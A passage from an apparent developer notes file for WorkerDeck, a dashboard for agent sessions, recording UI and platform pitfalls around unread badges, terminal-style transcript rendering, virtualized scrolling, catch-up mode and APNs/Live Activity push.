  `visibility` (never unmounting: rows must lay out so the virtualizer measures and the reveal is
  one paint) and draws a `Loading...` line. `wd-hold-appear` holds it at `opacity: 0` and fades it
  in only after 600ms, so a healthy attach never paints it. `visibility` is also the one hiding
  property a descendant can turn back on, which is how that line stays visible inside a hidden root.
- **The reveal must paint already at the bottom, and the follow spring cannot do it.** Even
  `scrollToBottom('instant')` defers behind a `requestAnimationFrame` (measured: revealTop 33,037
  against a final 34,459 on a 600-row fixture, a visible jump). What lands in the same frame is a
  layout effect on the hold's falling edge pressing `use-stick-to-bottom`'s own `state.scrollTop`
  setter, recorded in `ignoreScrollToTop` so the write is not read back as user intent.
- **The two "+N chars" markers are indistinguishable on screen, but only one fetches.** A result
  that arrives while you watch is never truncated (the head budget sits above both display budgets,
  so cutting a result already on screen buys a fetch for nothing). A live row's marker is the
  renderer's own display clip (no network); a reloaded row's marker is the wire truncation (only
  that one fetches), and only the wire one's label carries the `fetch the rest` suffix. Verify by
  attaching cold and watching the network panel; reading the transcript proves nothing.

## The unread badge (`proseCount`, watermarks)

- **The badge counts prose, not activity, and the two counters must not be confused.**
  `SessionInfo.proseCount` (scored by `transcriptProse`) is what `unseenCount` diffs against a
  watermark; `activityCount` is every content block and is what sorting, "has anything happened at
  all," and dormancy read. Repointing either at the other undoes one of the two features. A session
  that ran forty tools and said nothing badges zero, on purpose.
- **A watermark persisted before prose counting has no `prose`, and that absence reads as caught up.**
  Reading it as 0 instead would badge every previously-visited session with its entire prose history
  the first time it polls. Same rule in the Swift mirror (`Watermarks.swift`). There is no rows or
  turns fallback: `proseCount` is in every 1.x gateway, and a record without it badges nothing.
- **A mark's `itemCount` belongs to its `conversation`; `activity` and `prose` are lifetime.** The
  item count is a transcript position, so a newer conversation's reading replaces it, an older or
  unnamed one (a late final mark from a view that has not seen the cut) never raises it, and only
  the same conversation takes the max. `catchUpItems` starts a recap at 0 when the mark was taken in
  another conversation. A view of a past conversation marks nothing. Rust mirror:
  `crates/core/src/vm/watermarks.rs`, checked by the `watermarks.*` goldens.
- **A caller that knows nothing about prose must pass `undefined`, never 0.** `Watermarks.mark`
  keeps the previous `prose` when the argument is absent, so a mark of 0 would walk a real prose
  watermark back and re-badge everything the operator had read.
- **A `user_message` scores zero prose: the human wrote it, so it cannot be unread by them.**
  Counting it badged the sender's own prompt, because the watermark only advances when the polled
  sessions list ticks while the session view is mounted and visible: send, navigate away inside that
  window, and your own message came back as one unread.
- **The badge's colour answers "is this waiting for me", which a working session is not.** Grey
  while `state === 'working'`, accent once it has stopped, and accent for `attention` because a
  pending approval does want a person. Painting a working session accent made every mid-turn
  increment look like a finished turn.
- **The badge cannot flip mid-stream, and that is a wire fact.** Unread is derived entirely from the
  polled REST rollup; `transcriptProse(stream_delta)` is 0 exactly as `transcriptActivity`'s is, and
  `assistant_message` is emitted per completed message. The badge is correct within one poll (<=2s
  busy) of a message completing. Making deltas count is precisely what those zeros exist to prevent.

## Terminal theme (`transcriptVariant: 'terminal'`)

- **The free-text prompt field grows by whole lines only because it has no padding.** `PromptInput`
  (the question card's "Other..." and the permission card's deny reason) is a `textarea` with
  `field-sizing: content`; its `line-height` is `--term-line` and the field sets no padding, so
  every height it takes is an exact multiple of the cell. Adding vertical padding, or a pixel cap
  instead of `calc(8 * var(--term-line))`, takes it off the grid. Where `field-sizing` is
  unsupported (Firefox) it degrades to a one-line scrolling box, which is the intended fallback.
- **Enter sends and Shift+Enter is the newline, in the prompts as well as the composer, and the
  `isComposing` guard is not optional.** Without it an IME's candidate-confirming Enter submits a
  half-typed answer.
- **Selectability is declared, never inherited.** `.term-press` sets `user-select: text` explicitly
  because a transcript is read far more often than it is opened. The user band (`.term-user`) must
  do the same: a block with no declaration inherits whatever the host gives it (selectable on web,
  not selectable in the VS Code webview), and a block that cannot host a selection endpoint doesn't
  refuse the drag, it makes the selection jump to the next valid position above it, which reads as
  a layout bug rather than a missing declaration. Anything neither `.term-press` nor ordinary text
  must state both `user-select` and `cursor`. A user prompt renders inside `StickyPromptLane`,
  which is `pointer-events: none` so the head overlay can't trap the pointer; the prompt sits
  *inside* that lane, so it inherits `none` and can't take a mousedown unless
  `[data-sticky-lane] > [data-index]` hands the pointer back to the real row.
- **The gutter markers are the CLI's, and they are the whole of a row's identity.** `❯` is what you
  typed, `●` the model or a tool call, `⎿` that tool's output one level in, `✻` thinking, `!` a
  runner notice. Every renderer in `terminal/items.tsx` answers exactly two questions, which marker
  and what the body says; spacing, radius and border belong to `Row`/`Blank`/`Band`. `❯` is also
  `PROMPT_GLYPH`, shared with the composer's gutter, so both spellings keep the caret on the same
  column.
- **A run of exactly one tool call draws as the call itself, never as a one-line summary.**
  `RunRow` (`terminal/items.tsx`) falls through to `ToolRow` when `items.length === 1`; a run of
  two or more still draws `ToolRunRow`'s `runSummary(...)` row. This is a rendering rule only, the
  block model (`RunBlock`, its key, indices, expansion state) is untouched, and `blockHeight`
  (`height.ts`) prices the run-of-one case as `itemHeight(block.run[0], m)` to match. Shared with
  the native apps: `plan_run` in the Rust core's `planner.rs` falls through to `plan_tool_call` for the same case,
  because the summary would occupy the same one row while throwing away the tool's name, input and
  result preview.
- **`--term-font-size` and `--term-line` must be whole pixels.** A line height of `1.5 x 13px` is
  19.5px: every second row of a long transcript lands on a half-pixel, text visibly softens, and
  diff bands show a seam along their edge. `TerminalSurface` rounds what it is handed rather than
  passing it through.
- **`--term-bleed` is a contract between the scroller and every band.** A full-bleed run of rows (a
  diff hunk, the user's prompt band, a hover fill) cancels it with matched negative margin *and*
  padding, so its value must equal the scroller's own horizontal padding. `TerminalSurface` sets
  both together; a host that pads the scrolling element itself sees every band stop short of the
  edge with no error.
- **A diff's line numbers come from the wire, never the client.** They are protocol's `FilePatch`
  hunks; a patch whose hunks all start at `0` is the pre-approval case, and `TerminalDiff` renders
  it **without** a number column rather than a column of zeroes (`patch.hunks.some(h =>
  h.newStart > 0)`).
- **The card components have no terminal branch at all.** The terminal theme is a separate renderer
  the shell mounts *instead* of them, so nothing under `components/agent/` asks which variant it is
  in. The composer is the one exception: it lives outside the scroller, reads the variant from the
  panel-wide context, and draws its own terminal form.
- **The blank line between blocks is a row, not a margin, inside the virtualizer.** The virtualizer
  measures one element per item, so space between two items must be *part of* one of them or it
  goes unmeasured and the scrollbar drifts. Hence `term-row-gap` as padding on the measured
  wrapper, applied conditionally via `needsBlank` so a tool call and its output stay flush.
- **Affordances must cost no layout.** The hover fill is a background and the action buttons are
  absolutely positioned overlays one line tall, sitting in the blank line under their block, so
  `affordances={false}` changes no glyph's position; a new affordance may not be added as anything
  that occupies space. The bar overlaps the *next* virtual row's gap padding, and each virtual row
  is its own stacking context (`transform`), so the hovered row must be lifted (`z-index: 1`) or
  the next row swallows the click; the sticky head lane sits at `z-index: 2` to stay above that.
- **`ch` is measured off the live surface, never derived from the font size.** `CellMetrics.ch` is
  the advance of `0` in px (7.83px at 13px JetBrains Mono, not `13 * 0.6`), read by `measureCh` from
  an absolutely positioned probe. Every wrap column count in `height.ts` divides by it, so a derived
  value is wrong by a fraction of a cell per row.
- **A tool result's image is a fixed box of whole lines, reserved before the bytes arrive.**
  `IMAGE_BOX_LINES` (12, about 240px at an 18px line) is the box in all three states, pending,
  loaded, failed, because an image's intrinsic size is unknowable until fetched and a mount-
  corrected row brings back the growing scrollbar the height calculator exists to kill.
  `image-box.ts` is its own module so `items.tsx` (draws it) and `height.ts` (predicts it with no
  DOM) can't spell it twice; `test/image-box.test.ts` pins the spelling.
- **Verify against the real renderer, not the model.** jsdom has no text layout, so only a browser
  can check terminal-theme geometry. The playground is `cd packages/ui && pnpm dev`, port 5193,
  with console hooks including `__wdAudit` (height audit), `__wdCheckMapping`, `__wdPerf`,
  `__wdStream`/`__wdPinTrace`/`__wdReplay` (scroll-pin checks), and the "audit grid" button. Re-run
  after any change to row structure.
- **The scrubber's right lane anchors on the answer, not the turn end.** `buildMarks`
  (`packages/ui/src/components/agent/scrubber-marks.ts`) emits the turn mark for the last
  top-level assistant message of each segment and lets a `turn_result`, where one exists, decorate
  it (failed colour, `doneLine`). Building marks from `turn_result` items alone is history-blind: a
  resumed session, or one replayed after a gateway restart, carries no `turn_result` at all, and the
  right lane comes back empty while the left lane survives, which reads as a rendering bug rather
  than a missing input.
- **What pins the sticky prompt is a one-line `overflow: hidden` head, and the browser does the
  pinning.** The head re-renders the same row laid exactly over the real row's first line,
  `aria-hidden`, no pointer events. Each prompt row renders inside an absolutely positioned lane
  spanning its turn, with the head `position: sticky` inside it: `sticky` is inert on an absolutely
  positioned element itself but works on a child of one. A JS-written pin instead runs behind the
  compositor and wobbles under momentum scroll. Three edges: the head must be in its own absolutely
  positioned sub-lane, never in flow with a negative bottom margin (sticky confinement clamps the
  margin box, so a zero-height margin box lets the head overshoot the lane and puts two pinned
  prompts on screen during handoff); the lane is positioned with `top`, never the `translateY`
  every other row gets (sticky resolves at layout time, a transform is paint-only); and
  `rangeExtractor` must compute the active prompt from the virtualizer's own offset, not a ref,
  because the range pass runs before the render that would refresh it. A fourth: the head's sub-lane
  carries `z-index: 1`. Without it the head's opaque ground did not actually cover - the real row is
  a later sibling and carries `term-hoverable` (`position: relative`, for the row actions), so at
  `z-index: auto` the row's own text painted OVER the pinned head and the two read as one line of
  overlapping text. The lane above it is already a stacking context, so raising the sub-lane changes
  nothing else.
- **A focus-takeover guard keys on where the keyboard IS, not on how many times an effect ran.** A
  `mounted` ref (refuse first pass, follow after) is unsafe under React StrictMode: the dev-only
  remount preserves refs, so the second pass sees `mounted === true` and steals focus from a
  half-written message. `isTyping` must test the field's *content*, not its focus: VS Code keeps
  the composer focused at all times, so guarding on focus alone means the approval prompt can never
  take the keyboard.
- **The pulse frames are East-Asian ambiguous width.** Under an East-Asian locale a terminal may
  render them double-width and shift the line, so they are safe only inside a fixed-width box,
  which is exactly `.term-gutter` (one `--term-cell` wide). Anything writing to a real terminal
  must use the ASCII set instead. That held for the old `⋄ ◇ ◈ ◆` and holds identically for the
  braille block the marker now uses: the frames are `⠋ ⠙ ⠹ ⠸ ⠼ ⠴ ⠦ ⠧ ⠇ ⠏` at 90ms, and the rest
  frame under `prefers-reduced-motion` is `⠿`, all six dots. **The rest frame is now a choice
  rather than a freebie.** The old set rested on `◆` because the last frame *was* the brand mark;
  braille has no frame that reads as complete, so `⠿` is named explicitly and nothing about the
  marker is tied to `icon-loading.svg` any more. Every spinner on screen shares one frame: iOS
  derives it from the wall clock, and the web now does the same through a single shared ticker,
  so rows mounted turns apart still beat together.
- **`@fontsource/jetbrains-mono` has no braille, so the spinner always falls through the stack.**
  The package ships latin, latin-ext, cyrillic, greek and vietnamese subsets only, which means
  U+2800 is resolved by a later family in `--cw-font-mono` on every platform, every time. Menlo and
  SF Mono cover it, Consolas does not, which is why the stack carries `'DejaVu Sans Mono'` ahead of
  the bare `monospace` fallback for Linux. A residual tofu risk remains on Windows browsers with no
  covering mono face; there is no fix short of shipping a glyph, and the marker is decorative
  enough that we take it. On iOS the terminal draws in `UIFont.monospacedSystemFont` and CoreText
  resolves braille to Apple's own braille face, one whose advance is slightly wider than the mono
  cell; the gutter clips (`lineBreakMode = .byClipping`) and the ink is centred, so it lands, the
  same way `⎿` already does.
- **iOS has the spinner but not the shimmer.** The moving gradient over in-progress text is web
  only. SwiftUI and UIKit have no `background-clip: text`, so the iOS version needs a masked
  gradient over attributed text that also survives selection in the row's text view, and that is
  deferred rather than approximated. Until it lands, the working row and running tool titles are
  flat `--term-mark` on iOS and the two clients diverge there deliberately.
- **The vendored prompt-area's list continuation rewrites `- ` to `• ` in the MODEL, not just on
  screen.** A bulleted message would reach the agent as `• item`, which no markdown parser reads as
  a list and which the character grid has no cell for; it is switched off in `Composer`.
  `insertListContinuation` keys on `[•\-*] ` and reuses the line's own marker, so Enter after
  `- item` still inserts `\n- `. The terminal composer's gutter interrupt is `✕`, not `■`: the
  square would read as a *state* in a column where `●` and `◆` really are states, and `✕` is one of
  the few candidates that measures exactly 1ch in JetBrains Mono (`⏹`/`⏸`/`⏻` are 1.05-1.31 cells
  and break the grid).
- **iOS: a tap that stopped a scroll is not a press.** `TerminalRowCell`'s `UITapGestureRecognizer`
  measures movement in window coordinates, so during momentum scrolling the finger can be
  perfectly still while content slides under it: zero movement, tap recognizes, whatever drifted
  under the thumb expands. `handleTap` needs both signals: the scroll was already
  dragging/decelerating at touch-down (touching kills deceleration, reading it at tap time is too
  late), or `contentOffset` moved between touch-down and lift. `allowableMovement` stays at UIKit's
  default 10pt, and the tap recognizer must not recognize simultaneously with the pan recognizer,
  only with the text view's own.
- **Green means sub-agent in the transcript, and it is spent twice.** A settled mutating tool is
  already green on the gutter glyph (`items.tsx`, `TerminalPlanner.toolTone`), so sub-agent green
  goes on the Task's body instead, keeping green meaning "wrote to the workspace" on the gutter.
  Constraints on any change here: the summary strings in `tool-run.ts`/`height.ts`/`ToolRun.swift`/
  `TerminalPlan.swift` are rendered verbatim and are what the height calculator wraps, so a colour
  change is safe only while it changes no characters. iOS's `TermLine` carries one `tone` for the
  whole range (only `.font` is merged per-range), so "green label, dim tail" needs a
  `TerminalTextRun.make` change. Consecutive same-parent calls fold into a `RunBlock` with no
  `Agent(...)` label left to colour (accepted: a Task folds into a run only when childless). The
  spawner set is already spelled three times (`SPAWNER_NAMES`, `tool-icon.ts`,
  `JSONValue+Display.swift`), so the colour rule keys off block shape instead of a fourth spelling.
- **iOS: a selectable `UITextView` eats the first tap, and `cancelsTouchesInView` does not save
  you.** `BodyTextView.isSelectable = true` installs its own tap recognizer; the press recognizer
  lives on the cell's `contentView`, a superview, and UIKit resolves that conflict in the inner
  view's favour, so the first tap makes the text view first responder and never reaches
  `handleTap`. The fix is `tap.delegate = self` with `shouldRecognizeSimultaneouslyWith` returning
  `true`. That then breaks a guard: `handleTap` refuses a press while a selection stands (to avoid
  collapsing the block with the selection in it), but running simultaneously, the text view may
  have already cleared the selection by the time the handler fires. The selection length is
  therefore snapshotted at touch-down in `gestureRecognizer(_:shouldReceive:)`, and both readings
  must be zero.
- **iOS: gestures are the one surface no agent can test.** The simulator will not accept synthetic
  touches from an agent shell and the app target has no test host, so tap/press/selection rules are
  verified by a human thumb or not at all.

## Catch-up mode (the `unseen` boundary)

- **The setting gates the recap, not the send.** A message typed mid-turn always goes straight
  through for the engine to fold into the running turn; there is no Agent SDK option to hold it and
  no client offers to. Catch-up mode is the reading aid: the boundary row, faded rows above it, and
  the "N new rows since you were last here" bar.
- **The panel has no preference of its own: it reads `unseen`.** Off is `unseen={undefined}`, and
  the client decides. `SessionPanel` freezes the mark it was mounted with (`useCatchUp`), so
  toggling the setting only takes effect for sessions opened after.
- Each client owns its own storage: web `workerdeck.catch-up` in localStorage, VS Code
  `workerdeck.catchUpMode`, iOS `AppSettings.catchUpMode`. **The watermark keeps advancing either
  way**: it lives in its own store (`workerdeck.watermarks.v1`, `UnreadModel` on the phone) and the
  sessions-list unread badge reads it regardless, so turning catch-up off costs a marker, never a
  count.
- **iOS splices the seam twice, by design.** The phone has two renderers; the terminal path takes a
  boundary into `TerminalRows.build` and reports back the *row* it landed on (fade, rail mark and
  `jump` all need the row, not the item index), while the cards path inserts a divider before the
  boundary item. What they share is the counting (`Recap.swift`, the port of `packages/react`'s
  `recap.ts`). A takeover frame never carries the seam on any client: the boundary is a
  full-transcript index and a frame's rows are a filtered list.

## Web dashboard

- **Overriding a colour token lower in the tree needs its alias too.** `theme.css` has two tiers: a
  raw palette, then an `@theme inline` block mapping it to Tailwind's `--color-*`. Some go through a
  bridge alias (`bg-surface` -> `--color-surface: var(--surface)`, `--surface: var(--bg-surface)` on
  `:root`). A custom property is substituted where it is *declared*, so `--surface` resolves to the
  root's `--bg-surface` once and that colour inherits down; redefining `--bg-surface` on a subtree
  changes nothing for anything spelled `bg-surface`, silently. The dashboard's `.app-frame` sets
  `--bg`, `--bg-surface` *and* `--surface` for this reason.
- **`navigator.clipboard` does not exist on the origin this dashboard actually runs on.** It is
  gated on a secure context (HTTPS or localhost), and the normal deployment is plain HTTP on a LAN
  address. Copy through `copyText` (`packages/ui/src/lib/clipboard.ts`), which falls back to
  `document.execCommand('copy')` over an off-screen (not `display: none`) textarea, since a hidden
  element cannot hold a selection. Every copy affordance routes through it, including `CopyAction`,
  which gates its checkmark on the return value.
- **`crypto.randomUUID()` is gated on a secure context too**, undefined on exactly the deployment
  multi-gateway exists for (plain HTTP on a Tailscale name; `localhost` counts as secure).
  `newHostId()` (`packages/web/src/lib/hosts.ts`) falls back to building a v4 from
  `crypto.getRandomValues`, which carries no such gate.
- **The sub-agent frame round-trips through the URL, and three rules keep it from looping.**
  `SessionView` navigates `?subagent=<toolUseId>&sn=<n>` into the panel and folds the panel's
  `onSubagentChange` report back into the same param, so the URL stays the one truth about what is
  on screen. (1) No-op on match: the commonest report is the echo of our own request, so navigating
  again for it starts a cycle. (2) `sn` rides through unchanged when the panel entered a frame the
  URL didn't ask for (a Task row pressed in the transcript): the panel's request effect keys on the
  nonce, so a fresh nonce per report would re-request the frame it's merely describing. (3)
  `replace`, never `push`: a report is bookkeeping about state already on screen, so Escape does not
  mint a history entry. Consequence: a frame entered from inside the transcript leaves no history
  entry, so Back from it exits the page, not the frame; the strip's Back and Escape are the frame's
  own way out. `?reveal=<toolUseId>&rn=<n>` is a separate pair: a task has no agent behind it, so
  framing its tool-use id would select no items.
- **The VS Code webview stamps its first paint into the HTML, and declares no `connect-src` at
  all.** Every byte to a gateway rides postMessage. `img-src` allows http(s) for inline images on
  keyless gateways only, because header auth cannot ride an `<img>`. Everything the first paint
  needs (font mode, variant, terminal cell, affordances, panel font size) is stamped on
  `<html>`/`#root` rather than pushed over the bridge, because a postMessage arrives one tick late
  and these values decide every row's height; changing any of them re-renders the HTML.
- **The dashboard is a build artifact; the packages are not.** `pnpm dev:server` serves
  `packages/web/dist/` while every other package resolves to source through the
  `@workerdeck/source` condition. A long-running `pnpm dev:server` keeps serving the JS it started
  with, so a UI change needs the server restarted or `pnpm dashboard` re-run.
- **A Tailwind theme token cannot be re-pointed on a subtree, and `font-family` is not a token
  lookup at all.** `SessionPanel`'s `transcriptFont` stamps `data-agent-font='mono'` on its root;
  redefining `--cw-font-sans` there does nothing. First, `--font-sans: var(--cw-font-sans)` is
  declared in `@theme` at `:root`, and a `var()` inside a custom property resolves against the
  element that *declared* it, not the one that inherits it, so `--font-sans` carries the
  root-resolved sans stack down forever. Second, `body { font-family: var(--cw-font-sans) }`
  resolves once at `body`, and every descendant inherits the resolved stack, not the token. The fix
  sets all three: both tokens and `font-family` itself. The VS Code webview's equivalent gets away
  with tokens alone only because its override sits on `html`, the same element `:root` declares
  them on.
- **A flex container hands its parent its first item's baseline, not its text's.** The status bar's
  `items-baseline` alone was not enough: a rate-limit meter was `inline-flex` with a 13px
  `ProgressRing` as its first child, so the row took the circle's baseline and the number sat
  2.5px high. Meters are plain inline text now (the ring is `inline-block align-middle`), and
  `Badge` takes `items-baseline` with `self-center` on its dot/spinner. Rule: if a row must align
  on text, nothing decorative may be the first flex item.
- **The transcript is virtualized, and two things want to write `scrollTop`.**
  `use-stick-to-bottom`'s follow spring owns staying at the bottom; `@tanstack/react-virtual` wants
  to correct the offset whenever a row measures differently from its estimate. Split by regime in
  `TranscriptRows.tsx`: pinned, corrections are suppressed outright, since a correction that moves
  the viewport up reads to the follow logic as the user scrolling away and silently breaks the
  lock mid-stream. Escaped, the virtualizer corrects so scrollback holds still. `anchorTo`/
  `followOnAppend` stay at their defaults, and supplying `shouldAdjustScrollPositionOnItemSizeChange`
  *replaces* virtual-core's own default rules, so a major bump needs a re-read. A programmatic
  `scrollTop` write does not escape the bottom lock, only a real input event does (`handleScroll`
  reads user intent), so a test that "scrolls up" by assigning `scrollTop` proves nothing; escape
  it with a synthetic `WheelEvent`. Separately, the library's resize guard watches the *content*,
  while a composer that grows resizes the *scroller* (siblings in the panel's flex column): that
  class of size change the guard structurally cannot cover, hence a `ResizeObserver` of our own on
  the scroller's box, re-pinning only when already pinned.
- **The send re-pin is a held pin, not one `scrollToBottom('instant')`: a trackpad's momentum tail
  kills the one-shot.** On macOS a scroll-up keeps emitting wheel ticks for over a second after the
  fingers leave, and `handleWheel` reads any `deltaY < 0` as escape intent. One such tick landing
  after send unpins in the gap before `scrollToBottom`'s first rAF, whose `!state.isAtBottom` check
  then aborts the animation, so the send visibly does nothing. `repinToBottom`
  (`use-transcript-jumps.ts`) does four things a bare call does not: clears `escapedFromLock`,
  passes `ignoreEscapes` with a `duration` so the pin outlasts the tail, seeds `state.animation` by
  hand (the library installs its `ignoreEscapes` record only inside the first rAF, one frame too
  late for a tick in the send's own task), and presses `scrollTop` synchronously. Deliberate detach
  still wins: `stopScroll()` and drag-selection run ahead of the guard, and the hold expires before
  a reply's first row can arrive. `test/repin.test.ts` pins the synchronous-state contract.
- **A scroller resize escapes the bottom lock, and re-pinning alone does not stop it.** Growing the
  scroller (the composer collapsing back to one line after a multi-line send, an interrupt hint
  leaving at the turn's end) shrinks the maximum `scrollTop`, so the browser clamps the current one
  and reports the clamp as an ordinary scroll event. `handleScroll` reads that as scroll-up intent
  and escapes: `escapedFromLock` goes true and `isAtBottom` false **while the view still sits at
  the bottom**, so nothing looks wrong and the rest of the turn streams past unfollowed. The
  library's guard against exactly this, `resizeDifference`, is set only by its observer on the
  *content*, and our own scroller `ResizeObserver` runs before `handleScroll`'s deferred decision
  but used to race it: `scrollToBottom('instant')` re-pins, then the clamp unpins a millisecond
  later and the animation's `!state.isAtBottom` check aborts. So `absorbScrollerResize`
  (`use-transcript-jumps.ts`) sets `resizeDifference` itself, clearing it on the library's own
  rAF-then-task schedule, and leaves a live send pin's `state.animation` intact rather than letting
  `scrollToBottom` clear the `ignoreEscapes` hold mid-momentum-tail.
- **A new height epoch invalidates every remembered size, the measurements included**, since they
  were taken at the old width. `virtualizer.measure()` clears the size cache, but a row re-enters
  it only when its ResizeObserver fires, which needs a size *change*: a mounted row whose height
  survives the width change keeps its stale estimate forever, growing a phantom scroll tail. Two
  edges: `resizeItem` diffs against `measurementsCache`, which right after `measure()` is still the
  pre-wipe array, so an unchanged row diffs to zero and the write is skipped unless something reads
  a measurement first (e.g. `getTotalSize()`) to rebuild the array from estimates. And use
  `resizeItem` directly, never `measureElement(element)`, which is gated on scroll state and
  silently drops a measure that lands while a scroll is still hot, which a resize's own scroll
  anchoring makes routine.
- **A streamed event must re-render only what it touched, and identity is how the panel knows.**
  The panel commits on every event (~25/s while streaming), so anything rebuilt per pass that feeds
  a memo boundary or a context costs once per mounted row. Four places hold that line
  (`packages/ui`): `estimateBlockPx` caches run/task heights in `epoch.groups` by member identity
  (blocks are rebuilt every pass; the virtualizer re-estimates every unmeasured row on each
  recompute); `RowContent` is memoized on `sameRow` (key, positions, member items);
  `resolveAffordances` returns one object per combination and `PeerNamesProvider` keeps its Map
  while unchanged, because a fresh context value re-renders every row and action button; and
  `Composer` is memoized behind stable send handlers. All of them rely on the reducer never
  mutating an item in place. Count renders per commit with a fiber walk (`actualStartTime` of
  this commit AND the `PerformedWork` flag; either alone over-counts) before and after a change.
- **The virtualizer's key callback is its invalidation signal; `estimateSize` is not.** A fresh
  `getItemKey` rebuilds every row's position, a stable one rebuilds nothing on content changes.
  `keepsRowKeys` hands over a fresh callback when keys, count, the height epoch or gap change, or
  when an UNMEASURED row changed content (its estimate would go stale silently); measured rows
  correct from the DOM. Never make the callback stable through a ref alone.
- **The scrubber rebuilds marks only when what they read changes.** `nextRail` keeps the marks
  while the row keys, bookmarks, recap row and every item's mark inputs (`sameMarkInputs`: kind,
  id, parent, failure, level, addressed) hold, and the clusters while the rounded placements hold.
  A new field `buildMarks` reads must join `sameMarkInputs`, or its marks go stale. `buildClusters`
  is the reference, checked step by step in `test/scrubber.test.ts`. The remaining per-event mark
  style writes are real 1px moves of the proportional rail.
- **`useFlushSync` looks like dead weight and is not.** Turning it off silences a React
  "flushSync was called from inside a lifecycle method" warning (corrections fire from
  `measureElement`'s ref callback, inside the commit) but costs anchoring: over the same walk up
  through unmeasured rows, on holds the scrollback to the pixel, off let a step slide 112px under
  the reader.
- **A row the reader cannot see is not in the DOM.** Find-in-page and select-all reach only mounted
  rows, and a row's transient UI state (an expanded tool card) resets on unmount. Anything that
  needs to find a row must go through the virtualizer, not `querySelector`; catch-up's "jump" is a
  closure the transcript fills in (`jumpToRecapRef`) that re-aims after scrolling, since the offset
  it first targets is only a sum of estimates.
- **The transcript variant is a panel-wide context, not a transcript one.**
  `TranscriptVariantProvider` wraps `SessionPanel`'s whole tree, because the composer and the
  approval/question prompts render outside the scroller and still need to know. Scoped to the
  transcript alone, the prompts silently render as cards inside an otherwise terminal panel, with
  nothing erroring.
- **Pieces outside the transcript are separate `TerminalSurface`s, so they need the metrics passed
  too.** A surface sets the cell; one handed no `fontSize`/`lineHeight` falls back to the CLI's
  13/18. A host running the transcript at its editor's size while leaving the composer at the
  default gets a caret on a different column from the conversation. `SessionPanel`'s
  `terminalMetrics` is one prop feeding all three.
- **The markdown renderer puts list markers in the gutter cell, not in CSS list styling.**
  `components/terminal/markdown.tsx`'s `li` component renders a `.term-gutter` marker cell plus a
  `.term-body`; `terminal.css` sets `.term-md .term-list { list-style: none }` and the marker comes
  from `.term-li > .term-gutter::before` (content `-`, or the ordinal counter for `term-list-
  ordered`), so it costs grid columns (`- ` is 2, `1. ` is 3) rather than a typographic indent that
  would misalign wrapped lines. This goes through a Streamdown component map rather than overriding
  the renderer's default classes; `cards` keeps the renderer's defaults on purpose.
- `SessionPanel`'s `header` prop takes a function when an embedder wants the session-actions (`⋯`)
  menu in its own chrome: called with the menu and the status bar, then rendered without them. The
  menu can only be built inside the panel (capability record, host-file verdict, dialog state), but
  an app with its own top bar wants it there, hence the seam rather than a second menu.

## APNs push (the CLI's forwarder)

- **`apns.topic` must equal `PRODUCT_BUNDLE_IDENTIFIER` in `apps/ios/project.yml`.** No shared
  constant, no validation; a wrong topic just gets a rejected push. `keyFile` is a path resolved
  relative to the config file, never key contents (the `.p8` belongs in a password manager, not
  gitignore; it downloads once, and a team gets only two active keys). There is deliberately no
  `environment` config key: environment is a property of each device token, not the server.
  `examples/dev-server.config.mjs` is the worked example.
- **The push `category` is a wire contract with the iOS app.** `forwarder.ts`'s `CATEGORY` sends
  `PERMISSION_REQUEST` / `SESSION_EVENT`; the app registers Approve/Deny under those exact
  strings (`PushPayload.swift`). Neither side errors on a mismatch, the notification just arrives
  with no buttons. Renaming one half means shipping both; an older app keeps the old string. Same
  reason `pnpm smoke:push` builds its payload through `buildPush` rather than by hand: a
  hand-rolled payload has no `sessionId`, `PushPayload.init?` returns nil, and the tap goes
  nowhere.
- **A Live Activity is a different push type AND topic.** `apns-push-type: liveactivity` pairs
  with `apns-topic: <bundleId>.push-type.liveactivity`; `ApnsRequest.pushType` defaults to
  `'alert'` so existing callers are unaffected, and `topicFor` is the only place the suffix is
  added.
- **Three tokens, two registries.** The alert token and the Live Activity push-to-start token are
  device-level, in `apns-devices.json`. Per-card update tokens churn every turn and live in
  `apns-activities.json`, keyed `(deviceToken, sessionId)`. `POST /apns/devices` treats
  `liveActivityStartToken` and `notify` as three-state: omitted leaves the record alone (so an
  app built before the field ships doesn't erase it on every launch), `null`/absent-array clears
  it. **`[]` is a real answer** ("no alerts at all") and must not collapse with "field absent."
  Absent `notify` falls back to `DEFAULT_NOTIFY` (`devices.ts`): every type but `session_closed`.
- **`session_blocked` is never a `notify` entry; it rides on `permission_requested`** (`wantsNotification`).
  The iOS app always sends an explicit list, and a gateway older than the type answers 400 to a list
  carrying an entry it does not know, so a new app naming it would lose push on every older gateway.
  `SessionNotifier` sends it on the transition into `statusLabel.waitingOn: 'human'` only, seeded from
  `info()` at watch time, so a wake or a hot reload of an already blocked session does not push again.
- **Filtering is per device, in the forwarder, not the emitter.** `SessionNotifier` emits all four
  types; `deliver` in `forwarder.ts` drops them per `DeviceRecord`. Webhooks have their own
  `events` list. A device that wants nothing keeps its token registered, so turning notifications
  back on is one POST, not a re-registration.
- **Every push collapses per session, per kind.** `buildPush` sets `collapseId:
  <COLLAPSE_PREFIX>:<hash(sessionId)>` (`p`/`t`/`e`/`c` per type), so a session with five pending
  tool calls shows one banner, not five; the requests themselves are still pending. **The
  per-kind prefix is load-bearing**: collapsing on session alone would let an approval silently
  overwrite a "turn finished" banner for the same session. `thread-id` only groups in
  Notification Center; it collapses nothing.
- **`canImport(ActivityKit)` is true on macOS, but `ActivityAttributes` is unavailable there.**
  `WorkerDeckActivity`'s conformance needs `#if canImport(ActivityKit) && os(iOS)` or `swift test`
  fails to compile, the only place the payload contract is tested.
- **`Activity` is not `Sendable`.** Every ActivityKit call from `@MainActor` is a Swift 6 "sending"
  error. `ActivityCoordinator` keeps stream handling `nonisolated`, passes only Strings to the
  actor, and the per-card watchers re-look-up the activity by **id** rather than capturing it.
- **The card's `agents` line is additive, and the first thing `shrink` gives up.** `ActivityAgent`
  is `{name, state}`, at most 4 running-first entries off `SessionInfo.subagents`; the Swift
  `ContentState.agents` is optional so an older app and an older gateway both degrade to no line.
  Answer buttons still go first, then agents, then any of the card's own text.
- **A running card's hero is the checklist step only when exactly one is `in_progress`.** The first
  of several would be a confident wrong answer, so two in flight say "Working…" instead.
- **A Live Activity's content state must carry dates as epoch-millisecond numbers, never `Date`.**
  ActivityKit decodes a pushed content state with a default `JSONDecoder` (seconds-since-2001
  strategy); a Unix timestamp in a `Date` field draws a countdown from the wrong century. For the
  same reason `phase` and `kind` are `String`, not enums: a Codable enum throws on an unknown
  value and the whole update is dropped, freezing the card instead of degrading it.
- **A Live Activity button has no `.authenticationRequired`.** The notification's Approve is a
